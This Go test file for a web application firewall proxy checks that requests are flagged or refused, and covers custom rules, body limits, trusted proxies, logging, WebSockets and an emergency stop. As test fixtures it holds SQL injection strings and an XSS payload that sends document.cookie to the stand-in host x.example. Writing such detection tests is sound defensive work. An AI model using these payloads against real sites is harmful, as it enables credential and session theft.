package waf

import (
	"bytes"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/sjgmdcx/artexxetra/defensive/internal/weblog"
)

// All of this is made up.

const injection = "/item?id=1%27%20UNION%20SELECT%20password%20FROM%20users--"

type setup struct {
	server *httptest.Server
	log    safeBuffer
	got    []string // what reached the application, with any body
}

func start(t *testing.T, cfg Config) *setup {
	t.Helper()
	s := &setup{}
	app := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		s.got = append(s.got, r.URL.RequestURI()+" "+string(body)+" from "+r.Header.Get("X-Forwarded-For"))
		io.WriteString(w, "ok")
	}))
	t.Cleanup(app.Close)
	cfg.Upstream, _ = url.Parse(app.URL)
	cfg.Log = &s.log
	h, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	s.server = httptest.NewServer(h)
	t.Cleanup(s.server.Close)
	return s
}

// ask sends one request and returns the status and the log line it made.
func (s *setup) ask(t *testing.T, method, path, contentType, body string, header ...string) (int, entry) {
	t.Helper()
	r, err := http.NewRequest(method, s.server.URL+path, strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	r.Host = "shop.example"
	r.Header.Set("User-Agent", "Mozilla/5.0")
	r.Header.Set("Accept", "*/*")
	if contentType != "" {
		r.Header.Set("Content-Type", contentType)
	}
	for i := 0; i+1 < len(header); i += 2 {
		r.Header.Set(header[i], header[i+1])
	}
	s.log.Reset()
	answer, err := http.DefaultClient.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	io.Copy(io.Discard, answer.Body)
	answer.Body.Close()
	var line entry
	// The line is written after the answer is sent.
	waitFor(func() bool { return json.Unmarshal(s.log.Bytes(), &line) == nil })
	return answer.StatusCode, line
}

var ordinary = [][3]string{
	{"GET", "/search?q=blue+shoes", ""},
	{"GET", "/search?q=men%27s+coat", ""},
	{"POST", "/basket", `{"item": 12, "note": "Please leave it with the neighbour at no. 4"}`},
}

func TestInjectionIsFlaggedThenRefused(t *testing.T) {
	for _, block := range []bool{false, true} {
		s := start(t, Config{Block: block})
		for _, c := range ordinary {
			kind := ""
			if c[2] != "" {
				kind = "application/json"
			}
			status, line := s.ask(t, c[0], c[1], kind, c[2])
			if status != 200 || line.Firewall != "" {
				t.Errorf("block %v, ordinary %s: %d %+v", block, c[1], status, line)
			}
		}
		if want := `/basket ` + ordinary[2][2]; !strings.HasPrefix(s.got[2], want) {
			t.Errorf("the body did not arrive whole: %q", s.got[2])
		}
		for _, attack := range [][4]string{
			{"GET", injection, "", ""},
			{"POST", "/login", "application/x-www-form-urlencoded", "user=admin&pass=%27+OR+1%3D1--+-"},
			{"POST", "/comment", "application/json", `{"text": "<script>document.location='//x.example/'+document.cookie</script>"}`},
		} {
			before := len(s.got)
			status, line := s.ask(t, attack[0], attack[1], attack[2], attack[3])
			switch {
			case !block && (status != 200 || line.Firewall != Flagged || len(s.got) != before+1 || line.FirewallRules == ""):
				t.Errorf("detecting, %s: %d %+v", attack[1], status, line)
			case block && (status != 403 || line.Firewall != Refused || len(s.got) != before):
				t.Errorf("blocking, %s: %d %+v", attack[1], status, line)
			}
		}
	}
}

func TestYourOwnRulesAndExclusions(t *testing.T) {
	s := start(t, Config{Block: true, Extra: `SecRule REQUEST_URI "@beginsWith /old-admin" "id:1001,phase:1,deny,status:404,msg:'virtual patch'"`})
	if status, line := s.ask(t, "GET", "/old-admin/x", "", ""); status != 404 || line.Firewall != Refused || line.FirewallRules != "1001" {
		t.Errorf("patch: %d %+v", status, line)
	}
	s = start(t, Config{Block: true, Exclude: []int{942100, 942190, 942270, 942360}})
	if status, line := s.ask(t, "GET", injection, "", ""); status != 200 {
		t.Errorf("excluded: %d %+v", status, line)
	}
	if _, err := New(Config{Upstream: &url.URL{}, Extra: "SecNonsense"}); err == nil {
		t.Error("a bad rule was accepted")
	}
}

func TestOtherMethodsNeedAllowing(t *testing.T) {
	// The Core Rule Set allows only GET, HEAD, POST and OPTIONS unless told.
	s := start(t, Config{Block: true})
	if status, line := s.ask(t, "DELETE", "/basket/12", "", ""); status != 403 || !strings.Contains(line.FirewallRules, "911100") {
		t.Errorf("by default: %d %+v", status, line)
	}
	s = start(t, Config{Block: true, Extra: `SecAction "id:900200,phase:1,pass,nolog,setvar:'tx.allowed_methods=GET HEAD POST OPTIONS PUT PATCH DELETE'"`})
	if status, line := s.ask(t, "DELETE", "/basket/12", "", ""); status != 200 || line.Firewall != "" {
		t.Errorf("allowed: %d %+v", status, line)
	}
}

func TestABodyPastTheLimit(t *testing.T) {
	big := `{"text": "` + strings.Repeat("a", 2000) + `"}`
	s := start(t, Config{BodyLimit: 1000})
	status, line := s.ask(t, "POST", "/upload", "application/json", big)
	if status != 200 || line.Firewall != "" || !strings.HasPrefix(s.got[0], "/upload "+big) {
		t.Errorf("flagging: %d %+v", status, line)
	}
	s = start(t, Config{Block: true, BodyLimit: 1000})
	if status, line := s.ask(t, "POST", "/upload", "application/json", big); status != 413 || line.Firewall != Refused || line.FirewallRules == "" || len(s.got) != 0 {
		t.Errorf("blocking: %d %+v", status, line)
	}
	// One path can be let through without its body being looked at.
	s = start(t, Config{Block: true, BodyLimit: 1000, Extra: `SecRule REQUEST_URI "@streq /upload" "id:1002,phase:1,pass,nolog,ctl:requestBodyAccess=Off"`})
	if status, line := s.ask(t, "POST", "/upload", "application/json", big); status != 200 || len(s.got) != 1 {
		t.Errorf("exempt: %d %+v", status, line)
	}
}

func TestOnlyATrustedProxyNamesTheVisitor(t *testing.T) {
	s := start(t, Config{})
	if _, line := s.ask(t, "GET", "/", "", "", "X-Forwarded-For", "192.0.2.9"); line.Source != "127.0.0.1" {
		t.Errorf("untrusted: %s", line.Source)
	}
	proxy, err := ParseProxy("127.0.0.1")
	if err != nil {
		t.Fatal(err)
	}
	s = start(t, Config{Trusted: []netip.Prefix{proxy}})
	// The visitor can write anything before what the proxy added.
	if _, line := s.ask(t, "GET", "/", "", "", "X-Forwarded-For", "198.51.100.1, 192.0.2.9"); line.Source != "192.0.2.9" {
		t.Errorf("trusted: %s", line.Source)
	}
	if !strings.HasSuffix(s.got[len(s.got)-1], "from 192.0.2.9") {
		t.Errorf("the application was told %q", s.got[len(s.got)-1])
	}
}

func TestTheLogIsOneTheServiceReads(t *testing.T) {
	s := start(t, Config{})
	s.ask(t, "GET", injection, "", "")
	e, err := weblog.Parse(strings.TrimSpace(s.log.String()))
	if err != nil {
		t.Fatal(err)
	}
	if e.Web.Firewall != Flagged || !strings.Contains(e.Web.FirewallRules, "942100") || e.Web.Path != "/item" {
		t.Errorf("read back: %+v", e.Web)
	}
}

type safeBuffer struct {
	mu   sync.Mutex
	text bytes.Buffer
}

func (b *safeBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.text.Write(p)
}

func (b *safeBuffer) Reset() {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.text.Reset()
}

func (b *safeBuffer) Bytes() []byte {
	b.mu.Lock()
	defer b.mu.Unlock()
	return bytes.Clone(b.text.Bytes())
}

func (b *safeBuffer) String() string { return string(b.Bytes()) }

func waitFor(done func() bool) {
	for range 500 {
		if done() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
}

func TestAWebSocketIsPassedOn(t *testing.T) {
	app := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		conn, rw, err := http.NewResponseController(w).Hijack()
		if err != nil {
			return
		}
		defer conn.Close()
		rw.WriteString("HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\r\n")
		rw.Flush()
	}))
	defer app.Close()
	upstream, _ := url.Parse(app.URL)
	var log safeBuffer
	h, err := New(Config{Upstream: upstream, Block: true, Log: &log})
	if err != nil {
		t.Fatal(err)
	}
	front := httptest.NewServer(h)
	defer front.Close()
	r, _ := http.NewRequest("GET", front.URL+"/live", nil)
	r.Header.Set("Connection", "Upgrade")
	r.Header.Set("Upgrade", "websocket")
	r.Header.Set("User-Agent", "Mozilla/5.0")
	r.Header.Set("Accept", "*/*")
	answer, err := http.DefaultClient.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	answer.Body.Close()
	var line entry
	waitFor(func() bool { return json.Unmarshal(log.Bytes(), &line) == nil })
	if answer.StatusCode != 101 || line.Status != 101 {
		t.Errorf("got %d, logged %+v", answer.StatusCode, line)
	}
}

func TestEmergencyStopFlagsWithoutRefusing(t *testing.T) {
	stopped := false
	s := start(t, Config{Block: true, Rate: 1, Stopped: func() bool { return stopped }})
	const attack = "/search?q=1%27+UNION+SELECT+username,password+FROM+users--"
	if status, line := s.ask(t, "GET", attack, "", ""); status != 403 || line.Firewall != Refused {
		t.Fatalf("before: %d %q", status, line.Firewall)
	}
	stopped = true
	for range 3 {
		if status, line := s.ask(t, "GET", attack, "", ""); status != 200 || line.Firewall != Flagged {
			t.Fatalf("stopped: %d %q", status, line.Firewall)
		}
	}
	stopped = false
	if status, _ := s.ask(t, "GET", "/", "", ""); status != 429 {
		t.Errorf("after: %d", status)
	}
}
